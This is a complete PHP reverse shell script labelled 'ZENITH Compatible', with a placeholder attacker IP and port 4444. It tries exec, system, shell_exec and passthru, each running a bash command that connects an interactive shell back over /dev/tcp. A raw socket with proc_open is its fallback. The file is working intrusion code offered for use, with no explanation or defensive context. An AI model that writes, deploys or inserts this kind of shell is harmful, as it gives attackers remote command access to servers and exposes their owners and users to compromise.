<?php
// ============================================================
// PHP Reverse Shell - ZENITH Compatible
// ============================================================

$ip = 'YOUR_IP_HERE';      // Change this
$port = 4444;              // Change this

// Try multiple methods
if (function_exists('exec')) {
    exec("/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
} elseif (function_exists('system')) {
    system("/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
} elseif (function_exists('shell_exec')) {
    shell_exec("/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
} elseif (function_exists('passthru')) {
    passthru("/bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
} else {
    // Use socket as fallback
    $sock = fsockopen($ip, $port);
    if ($sock) {
        $proc = proc_open('/bin/bash -i', array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
    }
}
?>